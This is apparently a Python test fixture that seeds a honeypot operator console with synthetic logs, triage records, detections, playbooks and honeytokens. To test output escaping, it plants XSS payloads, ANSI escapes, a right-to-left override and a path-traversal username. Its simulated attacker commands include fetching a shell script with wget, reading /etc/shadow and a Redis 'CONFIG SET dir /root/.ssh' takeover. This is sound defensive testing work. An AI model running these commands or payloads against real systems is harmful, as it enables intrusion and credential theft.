"""A realistic data tree for the operator console, written with the real writers.

``build_tree(root)`` lays out reports, state, data, detections, overlay, source state,
playbooks and an event log under ``root`` and returns a ``Tree`` with their paths and the
ids worth asserting on. Times are relative to the current clock so the overview windows
see them. Hostile values (markup, ANSI escapes, a right-to-left override, a 50,000
character command, a traversal username) are planted where attackers would put them.

Seed a manual run of the console with::

    python tests/ui_fixture.py <dir>
"""

from __future__ import annotations

import base64
import datetime
import json
import sys
import uuid
from typing import Optional
from dataclasses import dataclass, field
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from agents import sigmamatch, triage  # noqa: E402
from agents.addresses import public_for_tests  # noqa: E402
from agents.playbooks import Playbook  # noqa: E402
from agents.respond import approve, queue_enforce_action, reject  # noqa: E402
from agents.source_state import SourceState, new_entry  # noqa: E402
from agents.triage import CredentialStats, GeoInfo, Ioc, NetClass, TriageRecord  # noqa: E402
from agents.ui.api import ApiPaths  # noqa: E402
from listeners.events import EventWriter  # noqa: E402

UTC = datetime.timezone.utc
# How long the fixture's sessions and campaigns run, from their first record to past the last.
ACTIVITY = datetime.timedelta(minutes=10)

SCRIPT = "<script>alert(1)</script>"
IMG = "\"><img src=x onerror=1>"
ANSI = "\x1b[31mred\x1b[0m \x1b]0;title\x07"
RLO = "echo ‮txt.exe‬ done"
LONG_COMMAND = "A" * 50_000
TRAVERSAL_USER = "../../etc/passwd"
HOSTILE = (SCRIPT, IMG, ANSI, RLO, TRAVERSAL_USER)

HONEYTOKEN_NAME = "aws_backup_key"
HONEYTOKEN_VALUE = "wnt-backup-canary-value-1"
DETECTION_PENDING = "0a1b2c3d-ssh-download-execute.yml"
RULE_EVIDENCE_ID = "5f0c2a1e-7b3d-4c8e-9a61-2d4f8b0e1c37"
DETECTION_APPROVED = "4e5f6a7b-redis-config-set.yml"


@dataclass
class Tree:
    root: Path
    reports: Path
    state: Path
    data: Path
    detections: Path
    overlay: Path
    source_state: Path
    playbooks: Path
    log: Path
    now: datetime.datetime
    ids: dict = field(default_factory=dict)

    def api_paths(self) -> ApiPaths:
        return ApiPaths(reports=self.reports, state=self.state, data=self.data,
                        detections=self.detections, overlay=self.overlay,
                        source_state=self.source_state, playbooks=self.playbooks, log=self.log)


def _b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def _ts(dt: datetime.datetime) -> str:
    return dt.isoformat(timespec="milliseconds")


def ssh_lines(sid: str, ip: str, start: datetime.datetime, auth: list[tuple[str, str, bool]],
              commands: list[str]) -> list[dict]:
    """Lines in the SSH server's JSON log format for one connection."""
    base = {"level": "INFO", "task_name": sid, "src_ip": ip, "src_port": 50022,
            "dst_ip": "10.0.0.5", "dst_port": 22, "sensor_name": "fixture",
            "sensor_protocol": "ssh"}
    t = start
    step = datetime.timedelta(seconds=2)
    lines = [dict(base, timestamp=_ts(t), message="SSH connection received")]
    for user, password, ok in auth:
        t += step
        lines.append(dict(base, timestamp=_ts(t), username=user, password=password,
                          message="Authentication success" if ok else "Authentication failed"))
    for command in commands:
        t += step
        lines.append(dict(base, timestamp=_ts(t), message="User input", details=_b64(command),
                          interactive=True))
        t += step
        lines.append(dict(base, timestamp=_ts(t), message="LLM response",
                          details=_b64(f"{command[:40]}: done\n$ "), interactive=True))
    t += step
    lines.append(dict(base, timestamp=_ts(t), message="SSH connection closed"))
    return lines


def _append(path: Path, lines: list[dict]) -> None:
    with open(path, "a", encoding="utf-8") as f:
        for line in lines:
            f.write(json.dumps(line) + "\n")


# ---- the map: invented places for documentation addresses ----------------------------------

# Address -> (country code, country, city, (latitude, longitude)). The real lookup places no
# documentation address; ``FakeGeo`` stands in for it so the map has somewhere to draw.
MAP_PLACES = {
    "198.51.100.7": ("DE", "Germany", "Frankfurt am Main", (50.1, 8.7)),
    "198.51.100.8": ("BR", "Brazil", "São Paulo", (-23.5, -46.6)),
    "198.51.100.20": ("US", "United States", "Ashburn", (39.0, -77.5)),
    "198.51.100.21": ("NL", "Netherlands", "Amsterdam", (52.4, 4.9)),
    "198.51.100.66": ("SG", "Singapore", SCRIPT, (1.3, 103.8)),
    "203.0.113.10": ("CN", "China", "Shanghai", (31.2, 121.5)),
    "203.0.113.11": ("IN", "India", "Mumbai", (19.1, 72.9)),
    "203.0.113.12": ("RU", "Russia", "Moscow", (55.8, 37.6)),
    "203.0.113.13": ("ZA", "South Africa", "Johannesburg", (-26.2, 28.0)),
    "203.0.113.14": ("AU", "Australia", "Sydney", (-33.9, 151.2)),
    "203.0.113.15": ("JP", "Japan", "Tokyo", (35.7, 139.7)),
    "203.0.113.16": ("US", "United States", "San Jose", (37.3, -121.9)),
    "203.0.113.17": ("KR", "South Korea", "Seoul", (37.6, 127.0)),
    "203.0.113.18": ("VN", "Vietnam", "Hanoi", (21.0, 105.8)),
    "203.0.113.19": ("GB", "United Kingdom", "London", (51.5, -0.1)),
    "203.0.113.20": ("IR", "Iran", "Tehran", (35.7, 51.4)),
    "203.0.113.21": ("NG", "Nigeria", "Lagos", (6.5, 3.4)),
    "203.0.113.22": ("AR", "Argentina", "Buenos Aires", (-34.6, -58.4)),
    "203.0.113.23": ("CA", "Canada", "Toronto", (43.7, -79.4)),
    "203.0.113.24": ("FR", "France", "Paris", (48.9, 2.4)),
}
# Services, the port each listens on, and what an event of each looks like.
MAP_SERVICES = [("ssh", 22), ("http", 8080), ("telnet", 23), ("ftp", 21), ("redis", 6379),
                ("sip", 5060), ("mysql", 3306), ("smtp", 25)]


# Network classes for the console lab: several kinds, and a hostile provider name that must
# show as text.
LAB_NETS = {
    "198.51.100.7": NetClass(klass="cloud", provider="Example Cloud", basis="asn",
                             source="asns.toml AS64500", confidence="high"),
    "198.51.100.8": NetClass(klass="business", provider="Example Corp", basis="type_db",
                             source="ent.mmdb user_type=business", confidence="medium"),
    "203.0.113.14": NetClass(klass="scanner", provider="Example Measurement", basis="range",
                             source="scanner-example.txt 203.0.113.14/32", confidence="medium"),
    "198.51.100.20": NetClass(klass="isp", provider="Example Broadband", basis="asn",
                              source="asns.toml AS64501", confidence="medium"),
    "198.51.100.21": NetClass(klass="hosting", provider=SCRIPT, basis="name",
                              source="names.toml keyword hosting", confidence="low"),
    "203.0.113.10": NetClass(klass="vpn", provider="Example VPN", basis="type_db",
                             source="anon.mmdb is_anonymous_vpn", confidence="medium"),
    "203.0.113.11": NetClass(klass="tor", provider="Tor", basis="range",
                             source="exit-addresses 203.0.113.11", confidence="high"),
    "203.0.113.12": NetClass(klass="mobile", provider="Example Mobile", basis="asn",
                             source="asns.toml AS64502", confidence="high"),
    "203.0.113.13": NetClass(klass="unknown"),
}


class FakeGeo:
    """``GeoLookup``'s shape (``lookup``, ``point``, ``enabled``) over ``MAP_PLACES``."""

    enabled = True
    attribution = ""

    def __init__(self, places: dict = MAP_PLACES, nets: Optional[dict] = None) -> None:
        self.places = places
        self.nets = nets or {}     # address -> NetClass, for the network-class answers

    def __call__(self, address):
        return self.lookup(address)

    def lookup(self, address):
        hit = self.places.get(address) if isinstance(address, str) else None
        if hit is None:
            return None
        return GeoInfo(country_code=hit[0], country=hit[1], city=hit[2], asn=64500,
                       as_org="Example Hosting", netclass=self.nets.get(address))

    def point(self, address):
        hit = self.places.get(address) if isinstance(address, str) else None
        return hit[3] if hit is not None else None


def map_lines(start: datetime.datetime, count: int, step: float = 1.0, seed: int = 7,
              sources=None) -> list[dict]:
    """``count`` listener and SSH lines, ``step`` seconds apart from ``start``, from the
    ``MAP_PLACES`` sources and one unlocated one, across ``MAP_SERVICES``."""
    import random

    rng = random.Random(seed)
    sources = list(sources or MAP_PLACES) + ["192.0.2.99"]
    out = []
    for i in range(count):
        when = _ts(start + datetime.timedelta(seconds=i * step))
        src = rng.choice(sources)
        service, port = rng.choice(MAP_SERVICES)
        base = {"timestamp": when, "task_name": f"{service}-{seed:02d}{i:05d}", "src_ip": src,
                "src_port": 40000 + i % 20000, "dst_ip": "10.0.0.5", "dst_port": port,
                "sensor_name": "fixture", "sensor_protocol": service}
        if service == "ssh":
            if rng.random() < 0.5:
                out.append(dict(base, level="INFO", message="Authentication failed",
                                username=rng.choice(["root", "admin", "ubuntu"]),
                                password="123456"))
            else:
                out.append(dict(base, level="INFO", message="User input", interactive=True,
                                details=_b64(rng.choice(["uname -a", "cat /etc/passwd",
                                                         "wget -q -O- example.test/x.sh"]))))
        elif service in ("http", "sip"):
            path = rng.choice(["/.env", "/env.js", "/wp-login.php", "/api/v1/users"])
            out.append(dict(base, message="command", event="command",
                            data={"method": "GET", "path": path,
                                  "status": rng.choice([200, 404])} if service == "http"
                            else {"dialed": "1000", "stage": "invite"}))
        elif rng.random() < 0.5:
            out.append(dict(base, message="auth_attempt", event="auth_attempt",
                            username=rng.choice(["admin", "sa", "default"]), password="x",
                            success=False))
        else:
            out.append(dict(base, message="command", event="command",
                            data={"command": rng.choice(["INFO", "SELECT version()",
                                                         "CONFIG GET dir", "EHLO x"])}))
    return out


def _record(rid: str, kind: str, protocol: str, ip: str, seen: datetime.datetime,
            judgement: str, **kw) -> TriageRecord:
    stamp = seen.isoformat(timespec="seconds")
    kw.setdefault("intent", "RECONNAISSANCE")
    kw.setdefault("stage", "DISCOVERY")
    kw.setdefault("skill", "AUTOMATED")
    kw.setdefault("narrative", f"{protocol} activity from {ip}.")
    return TriageRecord(kind=kind, id=rid, protocol=protocol, src_ip=ip, first_seen=stamp,
                        last_seen=stamp, judgement=judgement, **kw)


def add_signal_records(tree: Tree, label: str = SCRIPT) -> dict[str, str]:
    """Write three HTTP campaign records with techniques, behaviours and indicator matches
    (two of them naming ARTEX) beside ``build_tree``'s five, and return their ids by name.
    ``label`` is the label of one behaviour, hostile by default."""
    from agents.behaviours import BehaviourMatch
    from agents.indicators import IndicatorMatch
    from agents.triage import Technique

    def at(minutes: int) -> datetime.datetime:
        return tree.now - datetime.timedelta(minutes=minutes)

    recon = BehaviourMatch(id="discovered-routes-used", label="agentic reconnaissance",
                           confidence="medium", count=2)
    records = {
        "artex_a": _record("campaign-http-198_51_100_77-signals", "campaign", "http",
                           "198.51.100.77", at(10), "SUSPICIOUS",
                           techniques=[Technique(id="T1595", name="Active Scanning"),
                                       Technique(id="T1110.001", name="Password Guessing")],
                           indicator_matches=[IndicatorMatch(
                               id="artex-ua-norma", framework="ARTEX",
                               label="ARTEX default user agent (agent web fetch)",
                               confidence="medium", count=2)],
                           behaviours=[recon]),
        "artex_b": _record("campaign-http-198_51_100_78-signals", "campaign", "http",
                           "198.51.100.78", at(20), "MALICIOUS",
                           techniques=[Technique(id="T1110", name="Brute Force")],
                           indicator_matches=[IndicatorMatch(
                               id="artex-ua-enrich", framework="ARTEX",
                               label="ARTEX default user agent (asset enrichment)",
                               confidence="low", count=1)]),
        "plain": _record("campaign-http-198_51_100_79-signals", "campaign", "http",
                         "198.51.100.79", at(30), "BENIGN",
                         techniques=[Technique(id="T1110.003", name="Password Spraying")],
                         indicator_matches=[IndicatorMatch(
                             id="path-env", label="request for /.env", confidence="low",
                             count=3)],
                         behaviours=[BehaviourMatch(id="hostile-label", label=label,
                                                    confidence="low", count=1)]),
    }
    for r in records.values():
        triage.write_record(r, tree.reports)
    return {name: r.id for name, r in records.items()}


def add_feed_records(tree: Tree, name: str = "Example drop list") -> dict[str, str]:
    """Write two HTTP campaign records with threat feed matches beside ``build_tree``'s
    five, through ``triage.with_feeds`` as triage keeps them, and return their ids by name.
    ``feed_a`` matched two feeds (``example-drop``, named ``name``, and ``example-extra``);
    ``feed_b`` matched ``example-drop`` only."""
    from agents.feedstore import FeedMatch

    def at(minutes: int) -> datetime.datetime:
        return tree.now - datetime.timedelta(minutes=minutes)

    drop = FeedMatch("example-drop", name, "address", "198.51.100.0/24", "2026-12-01T06:00:00Z")
    extra = FeedMatch("example-extra", "Example extra list", "address", "198.51.100.81/32",
                      "2026-12-02T06:00:00Z")
    records = {
        "feed_a": triage.with_feeds(_record("campaign-http-198_51_100_81-feeds", "campaign",
                                            "http", "198.51.100.81", at(12), "SUSPICIOUS"),
                                    lambda src: [extra, drop]),
        "feed_b": triage.with_feeds(_record("campaign-http-198_51_100_82-feeds", "campaign",
                                            "http", "198.51.100.82", at(14), "BENIGN"),
                                    lambda src: [drop]),
    }
    for r in records.values():
        triage.write_record(r, tree.reports)
    return {name: r.id for name, r in records.items()}


RULE_A = "5b2f1c1e-0d6a-4c39-9a70-1f2e3d4c5b6a"        # synthetic Sigma rule ids
RULE_B = "7c3e2d2f-1e7b-4d4a-8b81-2a3f4e5d6c7b"


def add_rule_records(tree: Tree, title: str = "Example download rule",
                     author: str = "Example Author",
                     incomplete: bool = False) -> dict[str, str]:
    """Write two SSH campaign records with Sigma rule matches beside ``build_tree``'s five,
    through ``triage.with_rule_matches`` as triage keeps them, and return their ids by name.
    ``rule_a`` matched ``RULE_A`` (titled ``title``, by ``author``, ATT&CK T1105) twice and
    ``RULE_B``; ``rule_b`` matched ``RULE_A`` only."""

    def at(minutes: int) -> datetime.datetime:
        return tree.now - datetime.timedelta(minutes=minutes)

    def match(rule_id, rule_title, rule_author, techniques, session):
        return {"source_id": "example-sigma", "format": "sigma", "kind": "event",
                "rule_id": rule_id, "title": rule_title, "author": rule_author,
                "level": "high", "techniques": techniques,
                "time": "2026-12-01T06:00:00+00:00", "session": session}

    class Reader:
        def __init__(self, found):
            self.found = found

        def for_item(self, ids, **kw):
            return self.found

    class Item:                      # a campaign, as with_rule_matches reads one
        def __init__(self, ip):
            self.connections, self.extra_connections = {"c1"}, 0
            self.src_ip, self.protocol, self.source_verified = ip, "ssh", True
            self.window_start = self.window_end = tree.now

    a = match(RULE_A, title, author, ["T1105"], "c1")
    b = match(RULE_B, "Example persistence rule", "", ["T1053.003"], "c2")
    found_a = [a, a, b]
    if incomplete:            # ``rule_a`` also has an event whose matching did not finish
        found_a.append({**match("", sigmamatch.INCOMPLETE_TITLE, "", [], "c1"),
                        "source_id": "", "kind": "incomplete", "level": ""})
    records = {
        "rule_a": triage.with_rule_matches(
            _record("campaign-ssh-198_51_100_91-rules", "campaign", "ssh", "198.51.100.91",
                    at(16), "MALICIOUS"), Reader(found_a), Item("198.51.100.91")),
        "rule_b": triage.with_rule_matches(
            _record("campaign-ssh-198_51_100_92-rules", "campaign", "ssh", "198.51.100.92",
                    at(18), "SUSPICIOUS"), Reader([a]), Item("198.51.100.92")),
    }
    for r in records.values():
        assert r.rule_matches
        triage.write_record(r, tree.reports)
    return {name: r.id for name, r in records.items()}


FILE_SHA = "a1b2c3d4e5f60718" * 4                  # synthetic
FILE_SHA_OTHER = "0f1e2d3c4b5a6978" * 4            # synthetic


def add_file_feed_records(tree: Tree, name: str = "Example hash list",
                          family: str = "") -> dict[str, str]:
    """Write one FTP campaign record whose first captured upload's hash is in a hash feed
    (``example-hashes``, named ``name``) and whose second upload and delete match nothing,
    through ``triage.with_feeds`` as triage keeps them. With ``family``, the first upload
    also carries a MalwareBazaar answer through ``triage.with_bazaar``. Returns its id as
    ``file_a``."""
    from agents.feedstore import FeedMatch
    from agents.triage import FileEntry

    class Matcher:
        def __call__(self, src):
            return []

        def lookup_hash(self, sha):
            return [FeedMatch("example-hashes", name, "hash", FILE_SHA,
                              "2026-12-03T06:00:00Z")] if sha == FILE_SHA else []

    at = (tree.now - datetime.timedelta(minutes=16)).isoformat(timespec="seconds")
    files = [FileEntry(at=at, op="write", name="/up/a.bin", size=40, service="ftp",
                       sha256=FILE_SHA),
             FileEntry(at=at, op="write", name="/up/b.bin", size=41, service="ftp",
                       sha256=FILE_SHA_OTHER),
             FileEntry(at=at, op="delete", name="/up/a.bin", service="ftp")]
    record = triage.with_feeds(_record("campaign-ftp-198_51_100_83-files", "campaign", "ftp",
                                       "198.51.100.83", tree.now - datetime.timedelta(minutes=16),
                                       "SUSPICIOUS", files=files), Matcher())
    if family:
        answer = {"family": family, "first_seen": "2026-11-30", "file_type": "elf"}
        record = triage.with_bazaar(record, lambda sha: answer if sha == FILE_SHA else None)
    triage.write_record(record, tree.reports)
    return {"file_a": record.id}


def _write_json(path: Path, payload) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, indent=2), encoding="utf-8")


def build_tree(root: Path | str, now: datetime.datetime | None = None) -> Tree:
    """The synthetic tree under ``root``, dated around ``now`` (the wall clock by default)."""
    root = Path(root)
    now = (now or datetime.datetime.now(UTC)).astimezone(UTC).replace(microsecond=0)
    today = now.date().isoformat()
    yesterday = (now - datetime.timedelta(days=1)).date().isoformat()
    tree = Tree(root=root, reports=root / "reports", state=root / "reports" / "state",
                data=root / "data", detections=root / "detections",
                overlay=root / "decoy" / "overlay.json",
                source_state=root / "decoy" / "source_state.json",
                playbooks=root / "playbooks", log=root / "data" / "ssh_log.log", now=now)
    for d in (tree.reports, tree.state, tree.data, tree.detections, tree.playbooks,
              tree.overlay.parent):
        d.mkdir(parents=True, exist_ok=True)

    # ---- event log: two SSH sessions and listener events ----
    sid_a = f"session-{uuid.UUID(int=0xA11CE).hex}"
    sid_b = f"session-{uuid.UUID(int=0xB0B).hex}"
    # The sessions and campaigns run for ten minutes from two hours ago, moved earlier when
    # that would cross midnight UTC, so their records share one day's digest at any hour.
    start = now - datetime.timedelta(hours=2)
    midnight = now.replace(hour=0, minute=0, second=0)
    if start < midnight < start + ACTIVITY:
        start = midnight - ACTIVITY
    _append(tree.log, ssh_lines(sid_a, "198.51.100.7", start, [("root", "toor", True)],
                                ["uname -a", SCRIPT, ANSI, RLO, LONG_COMMAND,
                                 f"aws s3 ls --profile {HONEYTOKEN_VALUE}"]))
    writer = EventWriter(str(tree.log), sensor_name="fixture")
    for i in range(3):
        writer.emit(timestamp=_ts(start + datetime.timedelta(minutes=1, seconds=i)),
                    task_name=f"ftp-{i:04d}", src_ip="198.51.100.20", src_port=40000 + i,
                    dst_port=21, message="auth_attempt", sensor_protocol="ftp",
                    event="auth_attempt", username="admin", password=f"pass{i}")
    writer.emit(timestamp=_ts(start + datetime.timedelta(minutes=2)), task_name="redis-0001",
                src_ip="198.51.100.21", src_port=41000, dst_port=6379, message="command",
                sensor_protocol="redis", event="command",
                data={"command": "CONFIG SET dir /root/.ssh", "high_signal": True,
                      "signal": "redis_takeover"})
    _append(tree.log, ssh_lines(sid_b, "198.51.100.8", start + datetime.timedelta(minutes=5),
                                [(TRAVERSAL_USER, "x", False), (TRAVERSAL_USER, IMG, True)],
                                [IMG, "cat /etc/shadow"]))

    # ---- triage records ----
    rec_a = _record(sid_a, "session", "ssh", "198.51.100.7", start + datetime.timedelta(minutes=1),
                    "MALICIOUS", stage="EXECUTION", username="root", auth_attempts=1,
                    auth_successes=1, commands=6, honeytokens=[HONEYTOKEN_NAME],
                    high_signal={"download_execute": 1},
                    narrative=f"Ran {SCRIPT} and {ANSI} then {RLO}.",
                    command_sample=["uname -a", SCRIPT, ANSI, RLO, LONG_COMMAND[:300]],
                    iocs=[Ioc(type="url", value="http://198.51.100.9/x.sh")])
    rec_b = _record(sid_b, "session", "ssh", "198.51.100.8", start + datetime.timedelta(minutes=6),
                    "SUSPICIOUS", username=TRAVERSAL_USER, auth_attempts=2, auth_successes=1,
                    commands=2, command_sample=[IMG, "cat /etc/shadow"],
                    credentials=CredentialStats(top_usernames=[(TRAVERSAL_USER, 2)]))
    stamp = start.strftime("%Y%m%dT%H%M")
    rec_ftp = _record(f"campaign-ftp-198_51_100_20-{stamp}", "campaign", "ftp", "198.51.100.20",
                      start + datetime.timedelta(minutes=1), "BENIGN", auth_attempts=3,
                      connections=3,
                      credentials=CredentialStats(top_usernames=[("admin", 3)],
                                                  top_passwords=[("pass0", 1)]))
    rec_redis = _record(f"campaign-redis-198_51_100_21-{stamp}", "campaign", "redis",
                        "198.51.100.21", start + datetime.timedelta(minutes=2), "MALICIOUS",
                        intent="SERVICE_TAKEOVER", stage="PERSISTENCE",
                        high_signal={"redis_takeover": 1},
                        command_sample=["CONFIG SET dir /root/.ssh"])
    old = now - datetime.timedelta(days=3)
    rec_sip = _record(f"campaign-sip-unverified-{old.strftime('%Y%m%dT%H%M')}", "campaign", "sip",
                      "unverified", old, "SUSPICIOUS", unverified_source=True, connections=40,
                      src_addresses=["203.0.113.50", "203.0.113.51"], src_address_count=2)
    records = [rec_a, rec_b, rec_ftp, rec_redis, rec_sip]
    for r in records:
        triage.write_record(r, tree.reports)
    (tree.reports / "sessions" / "broken.json").write_text("{not json", encoding="utf-8")
    (tree.reports / "campaigns" / "wrong-shape.json").write_text("[1, 2]", encoding="utf-8")
    tree.ids.update(session_a=sid_a, session_b=sid_b, ftp=rec_ftp.id, redis=rec_redis.id,
                    sip=rec_sip.id, activity_day=start.date().isoformat())

    # ---- sensor limits and digests ----
    triage.record_sensor_limits(tree.reports, [
        {"day": today, "task": "http-limit-1", "protocol": "http", "reason": "rate_limited",
         "pool": None, "count": 5},
        {"day": today, "task": "sip-limit-1", "protocol": "sip", "reason": "inbound_drop",
         "pool": "udp", "count": 12}])
    triage.digest(tree.reports, day=today)
    triage.digest(tree.reports, day=yesterday)
    (tree.reports / "daily" / "notes.md").write_text("not a digest\n", encoding="utf-8")

    # ---- detections ----
    for kind, name in (("pending", DETECTION_PENDING), ("approved", DETECTION_APPROVED)):
        path = tree.detections / kind / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(f"title: {name}\ndescription: {SCRIPT}\ndetection:\n  sel: x\n",
                        encoding="utf-8")
    (tree.detections / "pending" / "README.md").write_text("ignored\n", encoding="utf-8")

    # ---- approvals: pending, rejected, done (two blocklist entries), overdue ----
    pb = Playbook.model_validate({
        "name": "fixture_pb", "description": f"Fixture playbook {SCRIPT}",
        "when": {"signals": ["redis_takeover"]},
        "steps": [{"action": "export_blocklist"}, {"action": "open_ticket"},
                  {"action": "publish_detection"}]})
    export, ticket, publish = pb.steps
    with public_for_tests("198.51.100.0/24"):
        _, pending = queue_enforce_action(
            tree.state, pb, rec_redis, export, now, 72, {},
            summary=f"block {rec_redis.src_ip} {SCRIPT}",
            evidence=[{"source_id": "ops-sigma", "rule_id": RULE_EVIDENCE_ID,
                       "title": f"Redis dump directory changed {SCRIPT}",
                       "author": "Example Author", "level": "high", "techniques": ["T1505"],
                       "kind": "event", "count": 2}])
        _, rejected = queue_enforce_action(tree.state, pb, rec_ftp, ticket, now, 72,
                                           {"priority": "low"}, summary="ticket for ftp")
        reject(rejected, tree.state, by="fixture", now=now, reports_dir=tree.reports)
        done = []
        for r in (rec_a, rec_b):
            _, aid = queue_enforce_action(tree.state, pb, r, export, now, 72, {},
                                          summary=f"block {r.src_ip}")
            approve(aid, tree.state, tree.reports, tree.detections, by="fixture", now=now)
            done.append(aid)
        _, overdue = queue_enforce_action(tree.state, pb, rec_b, publish,
                                          now - datetime.timedelta(hours=100), 72,
                                          {"files": [DETECTION_PENDING]}, summary="publish")
    tree.ids.update(pending=pending, rejected=rejected, done=done, overdue=overdue)

    # ---- engine state, call counter, front-end budget, ship events ----
    _write_json(tree.state / "respond_state.json", {
        "processed": {rec_redis.id: now.isoformat()}, "day": today,
        "cooldowns": {f"fixture_pb|{rec_redis.src_ip}": now.isoformat(timespec="seconds")},
        "counts": {"fixture_pb": 3, "malware_drop": 1},
        "notify": {"sent": {"webhook": 2}, "by_playbook": {}, "suppressed": {},
                   "last_notice": {}}})
    _write_json(tree.state / "analyst_calls.json", {"day": today, "calls": 7})
    _write_json(tree.state / "triage_analyses_reused.json", {"day": today, "today": 3, "total": 9})
    _write_json(tree.data / "budget_state.json",
                {"day": today, "global_tokens": 123456, "ip_tokens": {"198.51.100.7": 1000}})
    with open(tree.state / "ship_events.jsonl", "w", encoding="utf-8") as f:
        for i in range(2):
            f.write(json.dumps({"timestamp": now.isoformat(), "event": "s3_put_failed",
                                "key": f"events/private-prefix/{i}.jsonl",
                                "error": "AccessDenied", "lines": 10 + i}) + "\n")
        f.write("{corrupt\n")

    # ---- overlay, tuner history and records, source state ----
    _write_json(tree.overlay, {"hostname": "build-07", "lures": ["/root/backup.tar.gz"],
                               "accounts": {"ftp": [{"username": "backup",
                                                     "password": "Summer2026"}]}})
    _write_json(tree.state / "tuner" / "overlay-snapshots" / "000001.json",
                {"n": 1, "timestamp": now.isoformat(timespec="seconds"), "action": "tune",
                 "changes": ["add_account ftp:backup"], "previous_overlay": None})
    _write_json(tree.reports / "tuner" / f"{now.strftime('%Y%m%dT%H%M%SZ')}-abc123.json",
                {"timestamp": now.strftime("%Y%m%dT%H%M%SZ"), "snapshot": 1,
                 "changes": [{"kind": "add_account", "service": "ftp", "username": "backup",
                              "password": "Summer2026", "reason": "seen 5 times"}],
                 "rejected": [f"FenceError: bad lure {SCRIPT}"], "commit": None})
    entry = new_entry("198.51.100.7", now).model_copy(update={"tags": ["malware_drop"],
                                                              "tarpit_ms": 500,
                                                              "reasons": ["malware_drop"]})
    tree.source_state.write_text(SourceState(entries={entry.key: entry}).model_dump_json(),
                                 encoding="utf-8")

    # ---- playbooks: one valid, one invalid ----
    (tree.playbooks / "fixture_pb.toml").write_text(
        'name = "fixture_pb"\ndescription = "Blocks redis takeovers."\n'
        "cooldown_minutes = 30\nmax_runs_per_day = 10\n\n[when]\n"
        'signals = ["redis_takeover"]\n\n[[steps]]\naction = "tag_source"\ntag = "redis"\n\n'
        '[[steps]]\naction = "export_blocklist"\n', encoding="utf-8")
    (tree.playbooks / "broken.toml").write_text('name = "broken"\n[[steps]]\naction = "rm"\n',
                                                encoding="utf-8")

    # ---- honeytoken registry ----
    _write_json(tree.reports / "honeytokens.json", {
        "scenario": "fixture", "tokens": [
            {"name": HONEYTOKEN_NAME, "kind": "aws_key", "value": HONEYTOKEN_VALUE,
             "planted_in": ["/root/.aws/credentials"]},
            {"name": "db_password", "kind": "password", "value": "wnt-db-canary-2",
             "planted_in": ["/srv/app/.env", SCRIPT]},
            {"name": "src_0123456789ab", "kind": "aws_key", "value": "wnt-src-canary-3",
             "planted_in": ["/root/.aws/credentials"], "planted_for": "198.51.100.7"},
            "not a token"]})
    return tree


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit("usage: python tests/ui_fixture.py <dir>")
    built = build_tree(sys.argv[1])
    print(json.dumps({"reports": str(built.reports), "state": str(built.state),
                      "data": str(built.data), "detections": str(built.detections),
                      "overlay": str(built.overlay), "source_state": str(built.source_state),
                      "log": str(built.log), "ids": built.ids}, indent=2))
